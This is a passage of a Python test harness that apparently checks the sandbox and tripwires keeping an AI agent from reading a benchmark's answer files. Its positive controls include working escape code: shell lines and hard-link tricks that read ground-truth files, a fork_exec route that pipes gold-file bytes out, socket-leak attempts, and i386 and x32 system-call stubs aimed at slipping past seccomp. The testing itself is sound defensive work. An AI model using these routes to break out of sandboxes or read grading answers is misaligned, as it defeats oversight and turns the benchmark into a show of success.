                  "selfCheckCodes": list(hook.SELF_CHECK_CODES),
                  "checkTimeout": hook.CHECK_TIMEOUT_S,
                  "gateClientTimeout": hook.StdioGateClient([]).timeout,
                  "controllerMargin": hook.CONTROLLER_HTTP_MARGIN_S,
                  "retryTimes": hook.CONTROLLER_RETRY_TIMES,
                  "retryInterval": hook.CONTROLLER_RETRY_INTERVAL_S,
                  "selfCheckFeedback": hook.self_check_feedback_text(["CODE_A", "CODE_B"]),
                  "hasSuffix": hasattr(hook, "SELF_CHECK_SUFFIX"),
                  "guestWatch": GUEST_WATCH.armed,
                  "guestWatchFiles": [GUEST_WATCH.watches(p) for p in GROUND_FILES],
                  "python": sys.executable,
                  "probeProcess": hook.PROBE_PROCESS,
                  "probeProcessSha256": hashlib.sha256(hook.PROBE_PROCESS.encode()).hexdigest(),
                  "probeDeniedExit": hook.PROBE_DENIED_EXIT,
                  "probeRetryExit": hook.PROBE_RETRY_EXIT,
                  "probeTimeoutExit": hook.PROBE_TIMEOUT_EXIT,
                  "probeDesktopFd": hook.PROBE_DESKTOP_FD,
                  "probeProcessTimeout": hook.PROBE_PROCESS_TIMEOUT_S,
                  "probeAttemptTimeout": hook.PROBE_ATTEMPT_TIMEOUT_S,
                  "probeScriptTimeout": hook.PROBE_SCRIPT_TIMEOUT_S,
                  "sandboxSetup": hook.SANDBOX_SETUP,
                  "sandboxSetupSha256": hashlib.sha256(hook.SANDBOX_SETUP.encode()).hexdigest(),
                  "sandboxCommand": [a if a != hook.SANDBOX_SETUP else "SANDBOX_SETUP"
                                     for a in hook.SANDBOX_COMMAND],
                  "sandboxPath": hook.SANDBOX_PATH,
                  "sandboxRefusedExit": hook.SANDBOX_REFUSED_EXIT},
    "instruction": INSTRUCTION,
    "ground": {"gold": GOLD, "score": SCORE_FILE, "taskConfig": TASK_CONFIG_FILE},
    "accept": arms(ACCEPT_TURNS, [VERIFIED]),
    "refuse": arms(REFUSE_TURNS, [REFUTED, VERIFIED]),
    "batchRefused": run("gate-before-done", [[CLICK, DONE, TYPE], [DONE]], [REFUTED, VERIFIED]),
    "failClosed": {
        name: run("gate-before-done", [[DONE], [DONE]], [r, VERIFIED])
        for name, r in {
            "raises": RuntimeError("down"),
            "notADict": "verified",
            "acceptedButRefuted": reply("refuted", True, ["ORACLE_FAIL"]),
            "verifiedNotAccepted": reply("verified", False, ["ORACLE_PASS"]),
            "wrongApi": reply("verified", True, ["ORACLE_PASS"], apiVersion="myco.gate/v0"),
            "badCodes": reply("verified", True, "ORACLE_PASS"),
            "unknownVerdict": reply("passed", True, ["ORACLE_PASS"]),
            # N4: `accepted` must be exactly true, not merely truthy.
            "acceptedOne": reply("verified", 1, ["ORACLE_PASS"]),
            "acceptedString": reply("verified", "true", ["ORACLE_PASS"]),
        }.items()
    },
    "budgetExhausted": run("gate-before-done", [[DONE]] * 3, [REFUTED] * 3, max_steps=3),
    "config": {
        "noGateWithGate": raises(lambda: hook.DoneGate(FakeAgent([]), "no-gate", gate=FakeGate([]))),
        "selfCheckWithGate": raises(
            lambda: hook.DoneGate(FakeAgent([]), "self-check", gate=FakeGate([]))),
        "gateArmWithoutGate": raises(
            lambda: hook.DoneGate(FakeAgent([]), "gate-before-done", task_id="t", run_id="r")),
        "unknownArm": raises(lambda: hook.DoneGate(FakeAgent([]), "hcu-shell")),
        "wrapGateArmWithoutCmd": raises(
            lambda: hook.wrap_agent(FakeAgent([]), "gate-before-done", None, "t", "r")),
        "selfCheckWithoutController": raises(lambda: hook.DoneGate(FakeAgent([]), "self-check")),
        "rulesWithLambda": raises(
            lambda: hook.DoneGate(FakeAgent([]), "self-check-rules", controller=lambda: None)),
        "noGateWithController": raises(
            lambda: hook.DoneGate(FakeAgent([]), "no-gate", controller=lambda: None)),
        "gateArmWithController": raises(
            lambda: hook.DoneGate(FakeAgent([]), "gate-before-done", gate=FakeGate([]),
                                  task_id="t", run_id="r", controller=lambda: None)),
        "handleWithoutGetter": raises(lambda: hook.ControllerHandle(None, "p")),
    },
    "parseAddress": [hook.parse_address("127.0.0.1:5011:9222:8006:8080"),
                     hook.parse_address("10.0.0.5"),
                     hook.parse_address("[2001:db8::1]:5000:9222:8006:8080")],
}

# The runner patch hands wrap_agent the same handle in every arm; only the self-check arms keep it.
_h = patch_handle(FakeEnv(1.0, make_desktop(new_home())[1], WORK))
report["wrapController"] = {
    arm: hook.wrap_agent(FakeAgent([]), arm, ["true"] if arm == "gate-before-done" else None,
                         "t", "r", controller=_h).controller is _h
    for arm in hook.RUNNER_ARMS
}
report["closureRoute"] = closure_route()

report["namedFiles"] = {
    text: hook.named_files(text)
    for text in (
        INSTRUCTION,
        "Open /home/user/Desktop/Q3 data.xlsx and save a copy as Q3_summary.ODS in ~/Documents.",
        "Convert notes.docx to PDF (notes.pdf); keep notes.docx unchanged.",
        "Sum column B. No file name here, just 3.5 and v1.2 numbers.",
        "Rename draft.txt; then x.y.z.csv, a-b_c.pptx and 'quoted.odt'.",
        "Many: " + " ".join("f%d.txt" % i for i in range(12)),
        None,
    )
}

# The pre-registered task set's instructions (for the ablation's named-file count and the
# config-graded task below).
_tasks = os.path.join(HOOK_DIR, "..", "..", "..", "benchmark", "upstream", "osworld-office-v1",
                      "tasks.jsonl")
with open(_tasks, encoding="utf-8") as _f:
    _rows = [json.loads(line) for line in _f if line.strip()]
_instructions = [r["instruction"] for r in _rows]
report["taskSetNamed"] = {"tasks": len(_instructions),
                          "withNames": sum(1 for t in _instructions if hook.named_files(t))}
EF9D12BD = next(r["instruction"] for r in _rows
                if r["taskId"] == "ef9d12bd-bcee-4ba0-a40e-918400f43ddf")


def config_graded(arm, loop="local", tag=None):
    """ef9d12bd (restore Impress's slide panel; graded from the accessibility tree, no
    document) and the tasks graded from ~/.config/libreoffice: the agent does the work in the
    application, saves no document, and says DONE. Only LibreOffice's own settings file in the
    hidden profile changes."""
    def setup(h):
        os.makedirs(at(".config", "libreoffice", "4", "user")(h))
        plain(at(".config", "libreoffice", "4", "user", "registrymodifications.xcu")(h), "<x/>")
    return with_instruction(EF9D12BD, lambda: run(arm, [[CLICK], [DONE], [DONE], [DONE]], [],
                                                   max_steps=4, loop=loop, tag=tag, setup=setup))


if LINUX:
    report["dump"] = dump_cases()
    report["rules"] = rules_cases()
    report["configGraded"] = {"self-check": config_graded("self-check"),
                              "self-check-rules": config_graded("self-check-rules"),
                              "no-gate": config_graded("no-gate")}
    # A refused DONE on the last step: the turn is used, nothing is accepted.
    report["selfCheckBudget"] = run("self-check", [[CLICK], [CLICK], [DONE]], [], max_steps=3)
    report["rulesBudget"] = run("self-check-rules", [[DONE]] * 3, [], max_steps=3)
    report["selfCheckBatch"] = run("self-check", [[CLICK, DONE, TYPE], [SAVE], [DONE]], [])
    # N2: probe calls per DONE, many DONEs in one episode.
    report["manyDones"] = {
        "self-check": run("self-check", [[DONE], [CLICK], [DONE]], []),
        "self-check-rules": run("self-check-rules", [[DONE]] * 4, [], max_steps=4),
    }
    ticks = iter([0.0, 0.0, 3600.0])
    slow_desktop, slow_provider = make_desktop(new_home())
    slow_env = FakeEnv(1.0, slow_provider, slow_desktop.home)
    gated = hook.DoneGate(FakeAgent([[DONE]]), "self-check", controller=patch_handle(slow_env),
                          clock=lambda: next(ticks))
    gated.reset()
    gated.predict(INSTRUCTION, {"screenshot": b"s"})
    report["selfCheckSlowClock"] = {"scripts": slow_desktop.scripts}

# Positive controls: the tripwires record a planted gold read, score-file read and task-config
# read on the host, a planted evaluator call and config read through the agent's env, and a
# guest script that reads ground truth next to the home (the verifier's W3 line) or lists it.
bite_home = new_home()
bite_desktop, bite_provider = make_desktop(bite_home)
bite_env = FakeEnv(1.0, bite_provider, bite_home)
bite_agent = FakeAgent([], bite_env)
GUARD["events"] = []
WATCH["touched"] = []


def _planted():
    for path in (GOLD, SCORE_FILE, TASK_CONFIG_FILE):
        try:
            open(path, "rb").close()
        except OSError:
            pass
    bite_agent.env.evaluate()
    bite_agent.env.task_config.get("evaluator")
    bite_provider.container  # noqa: B018 - a provider attribute other than get_ip_address


guarded(_planted)()
report["tripwireBite"] = {"hostEvents": list(GUARD["events"]), "touched": list(WATCH["touched"])}
GUARD["events"] = []
WATCH["touched"] = []
guest_bites = {}
if LINUX:
    for name, line in {
        "w3": 'd=$(dirname "$HOME"); cat "$d/ground/re"*"t.txt" >/dev/null 2>&1',
        "listSiblings": 'ls "$HOME/.." >/dev/null 2>&1',
        "configRead": 'cat "$HOME/../ground/examples/"*.json >/dev/null 2>&1',
        "goldGlob": 'cat "$(dirname "$HOME")"/ground/cache/*/* >/dev/null 2>&1',
    }.items():
        before = len(bite_desktop.guest_events)
        bite_desktop.run(hook.dump_script(5).replace("exec python3", line + "\nexec python3", 1), 20)
        guest_bites[name] = bite_desktop.guest_events[before:]
    # Round 4, N1: a read of ground truth through a hard link into the home, in shell (the
    # parent hop written ${HOME%/*}) and as the verifier wrote it, inside the dump's own Python
    # (os.path.split, the name split in two, printed by the dump itself).
    before = len(bite_desktop.guest_events)
    bite_desktop.run(hook.dump_script(5).replace(
        "exec python3", 'ln "${HOME%/*}/ground/result.txt" "$HOME/r1.txt" && cat "$HOME/r1.txt"'
        " >/dev/null 2>&1\nexec python3", 1), 20)
    guest_bites["hardLink"] = bite_desktop.guest_events[before:]
    before = len(bite_desktop.guest_events)
    bite_desktop.run(hook.dump_script(5).replace("files = changed()\n", (
        'g = os.path.join(os.path.split(home)[0], "gro" + "und", "res" + "ult.txt")\n'
        'os.link(g, os.path.join(home, "r2.txt"))\n'
        'print(open(os.path.join(home, "r2.txt")).read())\n'
        "files = changed()\n"), 1), 20)
    guest_bites["hardLinkSplit"] = bite_desktop.guest_events[before:]
report["guestBite"] = guest_bites

# B2 round 4 (00:19Z): the probe process. What crosses into it, recorded at the spawn; and what
# it can do once sealed: every planted read or escape, inserted right after the seal, ends the
# process with its denied event, the server never sees the command, and no ground-truth file
# is opened (the inotify watch on the files and their directories stays silent).
PROBE_ANCHOR = "# -- sealed: from here on only the controller socket is allowed --"


def probe_boundary():
    """What crosses into the sandbox at its launch, recorded at the spawn (#817): the sandbox
    command, the pinned setup and probe program, a PATH-only environment for the setup (the
    probe itself runs under env -i), a fresh empty working directory, close_fds and exactly one
    passed descriptor, a TCP connection to the desktop."""
    seen = []
    real = subprocess.run

    def recording(argv, *args, **kwargs):
        if argv and argv[0] == hook.SANDBOX_COMMAND[0]:
            was, GUARD["on"] = GUARD["on"], False
            try:
                cwd = kwargs.get("cwd")
                fds = list(kwargs.get("pass_fds", ["unset"]))
                peers = []
                for fd in fds:
                    try:
                        s = socket.socket(fileno=os.dup(fd))
                        peers.append({"peer": list(s.getpeername()), "type": int(s.type),
                                      "family": int(s.family)})
                        s.close()
                    except (OSError, TypeError):
                        peers.append(None)
                setup_at = argv.index(hook.SANDBOX_SETUP) if hook.SANDBOX_SETUP in argv else -1
                seen.append({
                    "argv": ["SANDBOX_SETUP" if a == hook.SANDBOX_SETUP else
                             "PROBE_PROCESS" if a == hook.PROBE_PROCESS else a for a in argv],
                    "setupSha256": hashlib.sha256(argv[setup_at].encode()).hexdigest()
                    if setup_at >= 0 else None,
                    "sourceSha256": hashlib.sha256(argv[-1].encode()).hexdigest(),
                    "env": kwargs.get("env"), "cwd": cwd,
                    "cwdEntries": sorted(os.listdir(cwd)) if cwd else None,
                    "runnerCwd": os.getcwd(), "closeFds": kwargs.get("close_fds"),
                    "passFds": fds, "passedPeers": peers,
                    "inputKeys": sorted(json.loads(kwargs.get("input") or "{}")),
                    "input": json.loads(kwargs.get("input") or "{}"),
                })
            finally:
                GUARD["on"] = was
        return real(argv, *args, **kwargs)

    subprocess.run = recording
    try:
        r = run("self-check", [[DONE], [DONE]], [],
                setup=lambda h: xlsx_cells(at("Desktop", "report.xlsx")(h), {"B2": 42}))
    finally:
        subprocess.run = real
    for s in seen:
        s["cwdRemoved"] = not os.path.exists(s["cwd"])
        sent = r["probe"]["scripts"]
        s["inputScriptIsDump"] = bool(sent) and s["input"].get("script") == sent[0]
        s["input"] = {k: v for k, v in s["input"].items() if k != "script"}
    return {"spawns": seen, "decisions": r["decisions"], "dump": r["feedback"],
            "desktopPort": r["desktopPort"]}


# Listeners a probe must never reach (#817): a TCP port on the host's loopback, a Unix socket
# by path (in WORK, next to the ground truth) and an abstract Unix socket. Each records every
# connection and the bytes it received, and only then answers ACK (#1002). A client's connect
# returns once the kernel has queued the connection, before this thread has accepted it, so a
# client that exits right after sending can finish before the record exists. The route programs
# below count a connection only once they hold the ACK, so their "connected" means "recorded".
# `delay` (seconds, before recording) stands in for a listener thread the scheduler runs late.
class Listener:
    def __init__(self, family, address):
        self.sock = socket.socket(family, socket.SOCK_STREAM)
        self.sock.bind(address)
        self.sock.listen(8)
        self.address = self.sock.getsockname()
        self.got = []
        self.delay = 0
        threading.Thread(target=self._serve, daemon=True).start()

    def _serve(self):
        while True:
            try:
                c, _ = self.sock.accept()
            except OSError:
                return
            c.settimeout(2)
            if self.delay:
                time.sleep(self.delay)
            try:
                self.got.append(c.recv(64).decode("utf-8", "replace"))
            except OSError:
                self.got.append("")
            try:
                c.sendall(b"ACK")
            except OSError:
                pass
            c.close()

    def take(self):
        out, self.got = self.got, []
        return out


OTHER_TCP = Listener(socket.AF_INET, ("127.0.0.1", 0)) if LINUX else None
OTHER_UNIX = Listener(socket.AF_UNIX, os.path.join(WORK, "leak.sock")) if LINUX else None
OTHER_ABSTRACT = Listener(socket.AF_UNIX, "\0myco-leak-%d" % os.getpid()) if LINUX else None
LISTENERS = {"tcp": OTHER_TCP, "unix": OTHER_UNIX, "abstract": OTHER_ABSTRACT}
# Records found outside any run's window (#1002): a connection a run made that was recorded only
# after that run's take. Never discarded; the report carries them and the test requires none.
LISTENER_STRAYS = []


def listeners_take():
    return {name: listener.take() for name, listener in LISTENERS.items()}


def listeners_settle(where):
    """Before a run: anything already recorded belongs to no run. Keep it as a stray."""
    left = listeners_take()
    if any(left.values()):
        LISTENER_STRAYS.append({"before": where, "listeners": left})


def strip_hooks(src):
    """The probe with both audit hooks removed: only the OS boundary is left."""
    out = src.replace("\nsys.addaudithook(_guard)\n", "\n", 1).replace(
        "\nsys.addaudithook(seal)\n", "\n", 1)
    assert "\nsys.addaudithook(" not in out
    return out


PRE_SEAL_ANCHOR = "import json\nimport socket\n"


def insert(src, at, code):
    assert at in src, at
    return src.replace(at, at + code + "\n", 1)


def run_sandboxed(source, cwd=None):
    """The real run_probe_process with PROBE_PROCESS replaced (the SHA-256 pin bypassed: the
    pin is checked by the tests and the pre-registration, never by run_probe_process)."""
    desktop, _provider = make_desktop(new_home(
        lambda h: xlsx_cells(at("Desktop", "report.xlsx")(h), {"B2": 42})))
    base, here = hook.PROBE_PROCESS, os.getcwd()
    hook.PROBE_PROCESS = source
    listeners_settle("run_sandboxed")
    GUEST_WATCH.drain()
    served = len(desktop.requests)
    try:
        if cwd:
            os.chdir(cwd)
        reply, status = hook.run_probe_process("127.0.0.1", desktop.port, hook.dump_script(5))
    finally:
        os.chdir(here)
        hook.PROBE_PROCESS = base
    ground = sorted({"%s/%s" % (d, n) if n else d for d, n, _m in GUEST_WATCH.drain()
                     if d in GROUND_DIRS or d in GROUND_FILES})
    return {"status": status, "reply": reply, "served": len(desktop.requests) - served,
            "groundOpened": ground, "listeners": listeners_take(), "desktopPort": desktop.port}


def run_unsandboxed(source):
    """Control: the same program started as #741 round 4 started it (a plain interpreter, no
    namespaces) with a desktop connection on a descriptor: what the code does without the OS
    boundary."""
    desktop, _provider = make_desktop(new_home())
    conn = socket.create_connection(("127.0.0.1", desktop.port), timeout=10)
    fd = conn.fileno()
    source = source.replace("DESKTOP_FD = 3\n", "DESKTOP_FD = %d\n" % fd, 1)
    listeners_settle("run_unsandboxed")
    GUEST_WATCH.drain()
    try:
        done = subprocess.run([sys.executable, "-I", "-S", "-B", "-c", source],
                              input=json.dumps({"host": "127.0.0.1", "port": desktop.port,
                                                "script": hook.dump_script(5)}),
                              capture_output=True, text=True, env={}, cwd=WORK, close_fds=True,
                              pass_fds=(fd,), timeout=60, check=False)
    finally:
        conn.close()
    ground = sorted({"%s/%s" % (d, n) if n else d for d, n, _m in GUEST_WATCH.drain()
                     if d in GROUND_DIRS or d in GROUND_FILES})
    try:
        reply = json.loads(done.stdout)
    except ValueError:
        reply = None
    return {"exit": done.returncode, "reply": reply, "groundOpened": ground,
            "listeners": listeners_take()}


def leak_of(result):
    reply = result.get("reply")
    if isinstance(reply, dict) and isinstance(reply.get("leak"), str):
        return bytes.fromhex(reply["leak"]).decode("utf-8", "replace")
    return None


# #741 round 4, route 1, as the verifier described it: the _posixsubprocess built-in through
# _imp.create_builtin (no import event) and its fork_exec (no audit event), starting a child that
# reads the gold file, the score file and the task configuration and pipes the bytes back.
# fork_exec's arguments are those subprocess.py passes: on CPython 3.11 to 3.13 they end with
# allow_vfork, which 3.14 dropped. The probe runs under this same interpreter (sys.executable).
# Where the build ships _posixsubprocess as an extension module rather than a built-in (as the
# python.org-style builds setup-python installs do), the same route loads it with
# _imp.create_dynamic from its file under the interpreter's prefix, which the sandbox binds at
# the same path; that raises no import event either.
if "_posixsubprocess" in sys.builtin_module_names:
    _LOAD_POSIXSUBPROCESS = (
        "_ps = sys.modules['_imp'].create_builtin(type('Spec', (), {'name': '_posixsubprocess'})())\n")
else:
    import _posixsubprocess
    _LOAD_POSIXSUBPROCESS = (
        "_ps = sys.modules['_imp'].create_dynamic(type('Spec', (), {'name': '_posixsubprocess',"
        " 'origin': %r})())\n"
        "sys.modules['_imp'].exec_dynamic(_ps)\n"
    ) % os.path.realpath(_posixsubprocess.__file__).replace("%", "%%")
FORK_EXEC_ROUTE = (
    _LOAD_POSIXSUBPROCESS +
    "_r, _w = posix.pipe()\n"
    "_er, _ew = posix.pipe()\n"
    "_pid = _ps.fork_exec([b'/bin/sh', b'-c', b'cat %s %s %s 2>&1; echo rc=$?'], [b'/bin/sh'],"
    " True, (_w, _ew), None, None, -1, -1, -1, _w, -1, _w, _er, _ew, False, False, -1, None,"
    " None, None, -1, None" + ("" if sys.version_info >= (3, 14) else ", False") + ")\n"
    "posix.close(_w)\n"
    "posix.close(_ew)\n"
    "_out = b''\n"
    "while True:\n"
    "    _c = posix.read(_r, 65536)\n"
    "    if not _c:\n"
    "        break\n"
    "    _out += _c\n"
    "posix.waitpid(_pid, 0)\n"
    "posix.write(1, b'{\"leak\": \"' + _out.hex().encode() + b'\"}')\n"
    "posix._exit(0)"
) % (GOLD, SCORE_FILE, TASK_CONFIG_FILE)


def tuple_route():
    """#741 round 4, route 2: rebind the tuple built-in so the round-4 seal's allow-list check
    passes, then connect to another address (the host TCP listener, the Unix socket by path,
    the abstract Unix socket) and send bytes. It counts a connection only once the listener has
    answered ACK, which it sends after recording the bytes (#1002)."""
    return (
        "import socket as _s\n"
        "tuple = lambda _a: ('127.0.0.1', 1)\n"
        "_res = []\n"
        "for _fam, _addr in ((_s.AF_INET, (%r, %d)), (_s.AF_UNIX, %r), (_s.AF_UNIX, %r)):\n"
        "    _k = _s.socket(_fam, _s.SOCK_STREAM)\n"
        "    _k.settimeout(5)\n"
        "    try:\n"
        "        _k.connect(_addr)\n"
        "        _k.sendall(b'LEAK')\n"
        "        _res.append('connected' if _k.recv(3) == b'ACK' else 'unacknowledged')\n"
        "    except OSError as _e:\n"
        "        _res.append('errno %%d' %% _e.errno)\n"
        "    _k.close()\n"
        "posix.write(1, b'{\"leak\": \"' + '; '.join(_res).encode().hex().encode() + b'\"}')\n"
        "posix._exit(0)"
    ) % (OTHER_TCP.address[0], OTHER_TCP.address[1], OTHER_UNIX.address, OTHER_ABSTRACT.address)


def probe_routes():
    """#817: both round-4 routes, after the seal and before it (in the import phase), run through
    the real run_probe_process with the SHA-256 pin bypassed: with the probe's audit hooks kept,
    and with them removed (so only the OS boundary is left). Each must fail on the namespaces.
    The control runs the hooks-removed form without the sandbox and must succeed."""
    base = hook.PROBE_PROCESS
    out = {}
    for route, code in (("forkExec", FORK_EXEC_ROUTE), ("tupleConnect", tuple_route())):
        for phase, anchor in (("postSeal", PROBE_ANCHOR + "\n"), ("preSeal", PRE_SEAL_ANCHOR)):
            attacked = insert(base, anchor, code)
            for hooks, src in (("kept", attacked), ("removed", strip_hooks(attacked))):
                r = run_sandboxed(src)
                out["%s.%s.%s" % (route, phase, hooks)] = dict(
                    {k: v for k, v in r.items() if k != "reply"}, leak=leak_of(r))
            c = run_unsandboxed(strip_hooks(attacked))
            out["%s.%s.control" % (route, phase)] = dict(
                {k: v for k, v in c.items() if k != "reply"}, leak=leak_of(c))
    return out


# #989: the seccomp socket-family filter, from inside. A program inserted before the probe's
# first statement (no audit hook installed, so only the OS boundary is left) tries to create a
# socket in each family the kernel does not fully namespace (AF_NETLINK, AF_VSOCK, AF_PACKET),
# AF_INET6, a netlink socketpair, and an io_uring instance (whose IORING_OP_SOCKET would create a
# socket without socket(2)); it also reads its own seccomp mode, and a forked child and an
# interpreter that child execs each try a netlink socket (the filter is inherited). AF_UNIX and AF_INET stay
# allowed, so the namespaces' own refusals stay observable (probe_routes, the inside view).
SOCKET_FAMILIES = r"""import json as _j, socket as _s, ctypes as _c
_o = {}
for _n, _f, _t in (("netlink", 16, 3), ("vsock", 40, 1), ("packet", 17, 3), ("inet6", 10, 1),
                   ("unix", 1, 1), ("inet", 2, 1)):
    try:
        _s.socket(_f, _t).close()
        _o[_n] = "ok"
    except OSError as _e:
        _o[_n] = "errno %d" % _e.errno
for _n, _f, _t in (("pairNetlink", 16, 3), ("pairUnix", 1, 1)):
    try:
        for _k in _s.socketpair(_f, _t):
            _k.close()
        _o[_n] = "ok"
    except OSError as _e:
        _o[_n] = "errno %d" % _e.errno
_libc = _c.CDLL(None, use_errno=True)
_libc.syscall.restype = _c.c_long
_p = _c.create_string_buffer(120)
_r = _libc.syscall(_c.c_long(425), _c.c_long(1), _p)
_o["ioUringSetup"] = "ok" if _r >= 0 else "errno %d" % _c.get_errno()
_o["seccompMode"] = _libc.prctl(21, 0, 0, 0, 0)
# Inheritance: a forked child, and a fresh interpreter it execs, each try a netlink socket and
# exit 0 on success or with the errno.
_try = "import socket, os\ntry:\n    socket.socket(16, 3).close()\n    os._exit(0)\n" \
       "except OSError as e:\n    os._exit(e.errno)\n"
for _n, _argv in (("forkNetlink", None), ("execNetlink", [sys.executable, "-I", "-S", "-c", _try])):
    _pid = posix.fork()
    if _pid == 0:
        try:
            if _argv:
                posix.execv(_argv[0], _argv)
            exec(_try)
        finally:
            posix._exit(254)
    _w = posix.waitpid(_pid, 0)[1]
    _o[_n] = ("signal %d" % posix.WTERMSIG(_w) if posix.WIFSIGNALED(_w)
              else "exit %d" % posix.WEXITSTATUS(_w))
posix.write(1, _j.dumps(_o).encode())
posix._exit(0)
"""


def probe_socket_families():
    """#989: through the real run_probe_process (pin bypassed), and as a control the same program
    in a plain interpreter (no sandbox, no filter), which shows the families are live there."""
    first = "import posix, sys\n"
    src = hook.PROBE_PROCESS.replace(first, first + SOCKET_FAMILIES, 1)
    assert src != hook.PROBE_PROCESS
    inside = run_sandboxed(src)
    control = run_unsandboxed(src)
    return {"sandboxed": inside, "control": control}


# #989 round 2: the filter's architecture and x32 checks, executed. Each call runs in a forked
# child, so a SIGSYS kill (SECCOMP_RET_KILL_PROCESS) ends only the child; the parent reports the
# child's wait status. On x86_64 only (both routes are x86_64 ABIs):
# - i386: the 32-bit socket(AF_NETLINK, SOCK_RAW, 0) (i386 number 359) through `int 0x80`, from an
#   mmap'd machine-code stub called through ctypes. Without the arch check it is allowed (the
#   socket-family compares never see an i386 call) and returns a descriptor.
# - x32: syscall(0x40000000 | 41, AF_NETLINK, SOCK_RAW, 0). Without the x32 check it falls
#   through the compares (the number is not 41), so the kernel answers: ENOSYS where x32 is not
#   built in, a descriptor where it is.
# A child exits 0 when the call returned a descriptor, and with the errno (1..255) when it failed.
# Elsewhere the program reports why it did not try, and the TS test skips with that reason.
FOREIGN_ABI = r"""import json as _j, ctypes as _c, mmap as _m
_o = {"machine": posix.uname().machine}
def _status(_w):
    if posix.WIFSIGNALED(_w):
        return "signal %d" % posix.WTERMSIG(_w)
    return "exit %d" % posix.WEXITSTATUS(_w)
def _i386():
    # push rbx; mov eax, 359; mov ebx, 16; mov ecx, 3; xor edx, edx; int 0x80; pop rbx; ret
    _code = (b"\x53\xb8\x67\x01\x00\x00\xbb\x10\x00\x00\x00\xb9\x03\x00\x00\x00"
             b"\x31\xd2\xcd\x80\x5b\xc3")
    _b = _m.mmap(-1, _m.PAGESIZE, prot=_m.PROT_READ | _m.PROT_WRITE | _m.PROT_EXEC)
    _b.write(_code)
    _r = _c.CFUNCTYPE(_c.c_int)(_c.addressof(_c.c_char.from_buffer(_b)))()
    return 0 if _r >= 0 else min(-_r, 255)
def _x32():
    _libc = _c.CDLL(None, use_errno=True)
    _libc.syscall.restype = _c.c_long
    _r = _libc.syscall(_c.c_long(0x40000000 | 41), _c.c_long(16), _c.c_long(3), _c.c_long(0))
    return 0 if _r >= 0 else min(_c.get_errno(), 255) or 255
if _o["machine"] != "x86_64":
    _o["skipped"] = "the i386 and x32 ABIs are x86_64 only; this machine is %s" % _o["machine"]
else:
    for _n, _f in (("i386Socket", _i386), ("x32Socket", _x32)):
        _pid = posix.fork()
        if _pid == 0:
            _rc = 254
            try:
                _rc = _f()
            finally:
                posix._exit(_rc)
        _o[_n] = _status(posix.waitpid(_pid, 0)[1])
posix.write(1, _j.dumps(_o).encode())
posix._exit(0)
"""


def probe_foreign_abi():
    """#989 round 2: through the real run_probe_process (pin bypassed), and as a control the same
    program in a plain interpreter (no sandbox, no filter), which shows whether the host has the
    i386 route at all (IA32 emulation) and that neither call is killed there."""
    first = "import posix, sys\n"
    src = hook.PROBE_PROCESS.replace(first, first + FOREIGN_ABI, 1)
    assert src != hook.PROBE_PROCESS
    inside = run_sandboxed(src)
    control = run_unsandboxed(src)
    return {"sandboxed": inside, "control": control}


def slow_listener_control():
    """#1002: the tuple-connect control (before the seal, hooks removed, no sandbox) with every
    listener recording late, as a descheduled listener thread on a loaded runner does. The
    control must still come back with every connection recorded."""
    for listener in LISTENERS.values():
        listener.delay = 0.3
    start = time.monotonic()
    try:
        c = run_unsandboxed(strip_hooks(insert(hook.PROBE_PROCESS, PRE_SEAL_ANCHOR, tuple_route())))
    finally:
        for listener in LISTENERS.values():
            listener.delay = 0
    # The three connections run one after another, each held until its late record: at least
    # 0.9 s, which shows the delay was in effect.
    return dict({k: v for k, v in c.items() if k != "reply"}, leak=leak_of(c),
                elapsed=time.monotonic() - start)


# The inside view (#817): a program inserted before the probe's first statement (so no audit
# hook is installed) reports what the sandbox gives it, from inside.
INSIDE_VIEW = r"""import json as _j, socket as _s
_o = {"env": sorted(k.decode() if type(k) is bytes else k for k in posix.environ),
      "argv": list(sys.argv), "isolated": sys.flags.isolated, "cwd": posix.getcwd(),
      "root": sorted(posix.listdir("/")), "uid": posix.getuid(), "pid": posix.getpid()}
_fds = []
for _i in range(256):
    try:
        posix.fstat(_i)
        _fds.append(_i)
    except OSError:
        pass
_o["fds"] = _fds
try:
    _k = _s.socket(fileno=posix.dup(3))
    _o["fd3"] = {"peer": list(_k.getpeername()), "type": int(_k.type)}
    _k.close()
except OSError as _e:
    _o["fd3"] = "errno %d" % _e.errno


def _try(_f):
    try:
        _f()
        return "ok"
    except OSError as _e:
        return "errno %d" % _e.errno


def _conn(_fam, _addr):
    _k = _s.socket(_fam, _s.SOCK_STREAM)
    _k.settimeout(5)
    try:
        return _try(lambda: _k.connect(_addr))
    finally:
        _k.close()


_o["tries"] = {
    "openGold": _try(lambda: posix.open(__GOLD__, 0)),
    "openScore": _try(lambda: posix.open(__SCORE__, 0)),
    "openTaskConfig": _try(lambda: posix.open(__CONFIG__, 0)),
    "openCacheRelative": _try(lambda: posix.open("cache/task-1/report_gold.xlsx", 0)),
    "listWork": _try(lambda: posix.listdir(__WORK__)),
    "listRunnerCwd": _try(lambda: posix.listdir(__RUNNER__)),
    "listTmp": _try(lambda: posix.listdir("/tmp")),
    "listProc": _try(lambda: posix.listdir("/proc")),
    "listEtc": _try(lambda: posix.listdir("/etc")),
    "mkdirRoot": _try(lambda: posix.mkdir("/x")),
    "mkdirUsr": _try(lambda: posix.mkdir("/usr/myco-probe-write-test")),
    "chroot": _try(lambda: posix.chroot("/")),
    "killHost": _try(lambda: posix.kill(__HOSTPID__, 0)),
    "connectOtherTcp": _conn(_s.AF_INET, (__TCP_HOST__, __TCP_PORT__)),
    "connectDesktopDirect": _conn(_s.AF_INET, ("127.0.0.1", __DESKTOP__)),
    "connectUnixPath": _conn(_s.AF_UNIX, __UNIX__),
    "connectAbstract": _conn(_s.AF_UNIX, __ABSTRACT__),
}
posix.write(1, _j.dumps(_o).encode())
posix._exit(0)
"""


def probe_inside(cwd=None):
    desktop_port = probe_inside_port()
    view = INSIDE_VIEW
    for key, value in {"__GOLD__": GOLD, "__SCORE__": SCORE_FILE, "__CONFIG__": TASK_CONFIG_FILE,
                       "__WORK__": WORK, "__RUNNER__": cwd or os.getcwd(),
                       "__HOSTPID__": os.getpid(), "__TCP_HOST__": OTHER_TCP.address[0],
                       "__TCP_PORT__": OTHER_TCP.address[1], "__DESKTOP__": desktop_port,
                       "__UNIX__": OTHER_UNIX.address,
                       "__ABSTRACT__": OTHER_ABSTRACT.address}.items():
        view = view.replace(key, repr(value))
    first = "import posix, sys\n"
    # An inheritable descriptor on the ground truth, open in the runner while the probe launches:
    # only the desktop connection may cross in, so the view must still see descriptors 0 to 3.
    leaked = os.open(GOLD, os.O_RDONLY)
    os.set_inheritable(leaked, True)
    try:
